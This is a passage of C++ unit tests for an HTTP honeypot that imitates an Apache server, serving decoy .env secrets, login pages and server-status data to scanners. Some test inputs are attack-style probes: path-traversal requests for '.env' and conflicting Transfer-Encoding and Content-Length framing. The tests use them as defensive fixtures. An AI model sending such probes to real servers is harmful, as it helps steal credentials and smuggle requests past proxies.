    const RawResponse after = client.request(raw_get("/", ask));
    EXPECT_EQ("HTTP/1.1 200 OK", after.status_line);
}

TEST(HttpWire, OptionsAnswers200WithAllow) {
    const Honeypot honeypot;
    RawClient client(honeypot.port());
    for (const char* target : {"/", "*", "/wp-login.php"}) {
        const RawResponse response = client.request(std::string("OPTIONS ") + target +
                                                    " HTTP/1.1\r\nHost: example.test\r\n\r\n");
        EXPECT_EQ("HTTP/1.1 200 OK", response.status_line) << target;
        EXPECT_NE(std::string::npos, response.header("Allow").find("OPTIONS")) << target;
        EXPECT_FALSE(response.header("Date").empty()) << target;
    }
}

TEST(HttpWire, UnknownMethodIs501KnownUnroutedIs405) {
    const Honeypot honeypot;
    RawClient client(honeypot.port());
    const RawResponse unknown = client.request("FOO / HTTP/1.1\r\nHost: example.test\r\n\r\n");
    EXPECT_EQ("HTTP/1.1 501 Not Implemented", unknown.status_line);
    EXPECT_NE(std::string::npos, unknown.body.find("501 Not Implemented"));
    const RawResponse lowercase = client.request("get / HTTP/1.1\r\nHost: example.test\r\n\r\n");
    EXPECT_EQ("HTTP/1.1 501 Not Implemented", lowercase.status_line);
    const RawResponse dav = client.request("PROPFIND / HTTP/1.1\r\nHost: example.test\r\n\r\n");
    EXPECT_EQ("HTTP/1.1 405 Method Not Allowed", dav.status_line);
    EXPECT_FALSE(dav.header("Allow").empty());
}

TEST(HttpWire, MissingHostInHttp11Is400) {
    const Honeypot honeypot;
    RawClient client(honeypot.port());
    const RawResponse response = client.request("GET / HTTP/1.1\r\nConnection: close\r\n\r\n");
    EXPECT_EQ("HTTP/1.1 400 Bad Request", response.status_line);
    EXPECT_NE(std::string::npos, response.body.find("400 Bad Request"));
    EXPECT_FALSE(response.header("Date").empty());
    EXPECT_EQ("Apache/2.4.52 (Ubuntu)", response.header("Server"));
}

TEST(HttpWire, PathsAreNormalizedLikeApache) {
    const Honeypot honeypot;
    RawClient client(honeypot.port());
    for (const char* path : {"//.env", "/./.env", "/admin/../.env"}) {
        const RawResponse response = client.request(raw_get(path));
        EXPECT_EQ("HTTP/1.1 200 OK", response.status_line) << path;
        EXPECT_NE(std::string::npos, response.body.find("DB_PASSWORD")) << path;
    }
    const RawResponse index = client.request(raw_get("/index.html"));
    EXPECT_EQ("HTTP/1.1 200 OK", index.status_line);
    EXPECT_NE(std::string::npos, index.body.find("<form"));
}

TEST(HttpWire, FaviconAndRobotsAnswer) {
    const Honeypot honeypot;
    RawClient client(honeypot.port());
    const RawResponse favicon = client.request(raw_get("/favicon.ico"));
    EXPECT_EQ("HTTP/1.1 200 OK", favicon.status_line);
    EXPECT_EQ("image/x-icon", favicon.header("Content-Type"));
    ASSERT_GE(favicon.body.size(), 4U);
    EXPECT_EQ(std::string("\x00\x00\x01\x00", 4), favicon.body.substr(0, 4));
    const RawResponse robots = client.request(raw_get("/robots.txt"));
    EXPECT_EQ("HTTP/1.1 200 OK", robots.status_line);
    EXPECT_NE(std::string::npos, robots.body.find("User-agent:"));
}

TEST(HttpWire, LoginPagesVaryByPath) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    const auto root = client.Get("/");
    const auto wp = client.Get("/wp-login.php");
    const auto pma = client.Get("/phpmyadmin/");
    ASSERT_TRUE(root);
    ASSERT_TRUE(wp);
    ASSERT_TRUE(pma);
    EXPECT_NE(root->body, wp->body);
    EXPECT_NE(root->body, pma->body);
    EXPECT_NE(wp->body, pma->body);
    for (const auto& body : {root->body, wp->body, pma->body}) {
        EXPECT_NE(std::string::npos, body.find("<form"));
        EXPECT_NE(std::string::npos, body.find("password"));
    }
}

TEST(HttpWire, DecoysRefuseWriteMethods) {
    const Honeypot honeypot;
    RawClient client(honeypot.port());
    const RawResponse deleted =
        client.request("DELETE /.env HTTP/1.1\r\nHost: example.test\r\n\r\n");
    EXPECT_EQ("HTTP/1.1 405 Method Not Allowed", deleted.status_line);
    EXPECT_EQ(std::string::npos, deleted.body.find("DB_PASSWORD"));
    const RawResponse put = client.request(
        "PUT /backup.sql HTTP/1.1\r\nHost: example.test\r\nContent-Length: 0\r\n\r\n");
    EXPECT_EQ("HTTP/1.1 405 Method Not Allowed", put.status_line);
}

/// The 429 wears Apache's shape: Server, Date and Retry-After present, at
/// most one Connection header, and the status named in the body.
void expect_rate_limit_shape(const RawResponse& response) {
    EXPECT_EQ("close", response.header("Connection"));
    EXPECT_EQ("Apache/2.4.52 (Ubuntu)", response.header("Server"));
    EXPECT_FALSE(response.header("Date").empty());
    EXPECT_FALSE(response.header("Retry-After").empty());
    EXPECT_LE(response.count("Connection"), 1U);
    EXPECT_NE(std::string::npos, response.body.find("429 Too Many Requests"));
}

TEST(HttpWire, RateLimit429HasApacheShapeAndOneConnection) {
    const Honeypot honeypot;
    RawClient client(honeypot.port());
    RawResponse response;
    for (int i = 0; i < 90 && response.status_line != "HTTP/1.1 429 Too Many Requests"; ++i) {
        response = client.request(raw_get("/nothing-here", "Connection: keep-alive\r\n"));
        ASSERT_FALSE(response.status_line.empty());
    }
    ASSERT_EQ("HTTP/1.1 429 Too Many Requests", response.status_line);
    expect_rate_limit_shape(response);
}

double status_field(const std::string& body, const std::string& name) {
    const std::size_t at = body.find(name + ": ");
    EXPECT_NE(std::string::npos, at) << name << " in " << body;
    return at == std::string::npos ? 0 : std::stod(body.substr(at + name.size() + 2));
}

TEST(HttpWire, ServerStatusArithmeticAgreesWithItself) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    const auto first = client.Get("/server-status?auto");
    ASSERT_TRUE(first);
    EXPECT_EQ(200, first->status);
    const double accesses = status_field(first->body, "Total Accesses");
    const double kbytes = status_field(first->body, "Total kBytes");
    const double uptime = status_field(first->body, "Uptime");
    ASSERT_GT(accesses, 0);
    // The host has been up about five days, as the shell reports,
    // not since a fixed date months ago.
    EXPECT_GT(uptime, 400000);
    EXPECT_LT(uptime, 600000);
    EXPECT_NEAR(accesses / uptime, status_field(first->body, "ReqPerSec"), 0.001);
    EXPECT_NEAR(kbytes * 1024 / uptime, status_field(first->body, "BytesPerSec"), 1.0);
    EXPECT_NEAR(kbytes * 1024 / accesses, status_field(first->body, "BytesPerReq"), 1.0);

    const auto second = client.Get("/server-status?auto");
    ASSERT_TRUE(second);
    EXPECT_GT(status_field(second->body, "Total Accesses"), accesses);
    EXPECT_GE(status_field(second->body, "Total kBytes"), kbytes);

    const auto html = client.Get("/server-status");
    ASSERT_TRUE(html);
    EXPECT_NE(std::string::npos, html->body.find("Apache Server Status for srv-web-03"));
    EXPECT_NE(std::string::npos, html->body.find("Restart Time:"));
    EXPECT_NE(std::string::npos, html->body.find("Current Time:"));
    EXPECT_NE(html->body, first->body);
}

TEST(HttpWire, ErrorPagesAnnounceTheExternalPort) {
    const Honeypot honeypot(0, "", 80);
    RawClient client(honeypot.port());
    const RawResponse response = client.request(raw_get("/nothing-here"));
    EXPECT_EQ("HTTP/1.1 404 Not Found", response.status_line);
    EXPECT_NE(std::string::npos, response.body.find("Port 80</address>"));
    EXPECT_EQ(std::string::npos, response.body.find("Port " + std::to_string(honeypot.port())));
}

long long total_accesses_of(const std::string& body) {
    const std::string marker = "Total accesses: ";
    const auto at = body.find(marker);
    EXPECT_NE(std::string::npos, at) << body;
    return std::stoll(body.substr(at + marker.size()));
}

/// One process lifetime: serve two status requests and leave the total
/// they reached in the shared persona state.
long long accesses_left_by_first_run(const std::shared_ptr<arapuca::core::PersonaState>& state) {
    const Honeypot honeypot(0, "", 0, state);
    auto client = client_for(honeypot.port());
    EXPECT_TRUE(client.Get("/server-status"));
    const auto second = client.Get("/server-status");
    EXPECT_TRUE(second);
    const long long before = second ? total_accesses_of(second->body) : 0;
    // Days of uptime at a quiet site's rate, not months of accesses.
    EXPECT_GT(before, 9000);
    EXPECT_LT(before, 20000);
    return before;
}

/// The restarted process: its first status answer still carries at least
/// the total the first process left, and an uptime of days.
void expect_accesses_after_restart(const std::shared_ptr<arapuca::core::PersonaState>& state,
                                   long long before) {
    const Honeypot honeypot(0, "", 0, state);
    auto client = client_for(honeypot.port());
    const auto first = client.Get("/server-status");
    ASSERT_TRUE(first);
    EXPECT_GE(total_accesses_of(first->body), before) << first->body;
    // The host has been up days, not since this process started.
    const auto at = first->body.find("Server uptime: ");
    ASSERT_NE(std::string::npos, at) << first->body;
    EXPECT_GE(std::stoll(first->body.substr(at + 15)), 5) << first->body;
}

// Across a restart the access count does not go backwards: the second
// process serves its first request and the total is still at least the
// one the first process left, not the shipped base plus one.
TEST(HttpServer, ServerStatusAccessesSurviveARestart) {
    auto state = std::make_shared<arapuca::core::PersonaState>();
    const long long before = accesses_left_by_first_run(state);
    expect_accesses_after_restart(state, before);
}

// A busy first run, thousands of scanner requests on top of the quiet
// site's arithmetic, is not mistaken for an old fixed-date total: the
// restarted process reports at least what was seen. The old "http" entry,
// which held such totals, is not read at all.
TEST(HttpServer, ServerStatusKeepsABusyRunsTotalAndIgnoresTheOldEntry) {
    auto state = std::make_shared<arapuca::core::PersonaState>();
    const long long before = accesses_left_by_first_run(state);
    state->record_accesses(arapuca::http::kServerStatusStateKey,
                           static_cast<std::uint64_t>(before) + 5000);
    expect_accesses_after_restart(state, before + 5000);

    auto legacy = std::make_shared<arapuca::core::PersonaState>();
    legacy->record_accesses("http", 2'000'000);
    const Honeypot honeypot(0, "", 0, legacy);
    auto client = client_for(honeypot.port());
    const auto status = client.Get("/server-status");
    ASSERT_TRUE(status);
    EXPECT_LT(total_accesses_of(status->body), 20000) << status->body;
}

}  // namespace

// Framing the library closes over is announced as closing: an invalid
// Transfer-Encoding and a faulty one (chunked next to a Content-Length)
// both end the connection, and the answer says so.
TEST(HttpWire, FaultyFramingAnnouncesConnectionClose) {
    const Honeypot honeypot;
    {
        RawClient client(honeypot.port());
        const RawResponse response = client.request(
            "POST /login HTTP/1.1\r\nHost: example.test\r\n"
            "Transfer-Encoding: gzip\r\nContent-Length: 4\r\n\r\nbody");
        EXPECT_EQ("close", response.header("Connection")) << response.status_line;
    }
    {
        RawClient client(honeypot.port());
        const RawResponse response = client.request(
            "GET /nothing-here HTTP/1.1\r\nHost: example.test\r\n"
            "Transfer-Encoding: chunked\r\nContent-Length: 0\r\n\r\n0\r\n\r\n");
        EXPECT_EQ("close", response.header("Connection")) << response.status_line;
    }
}
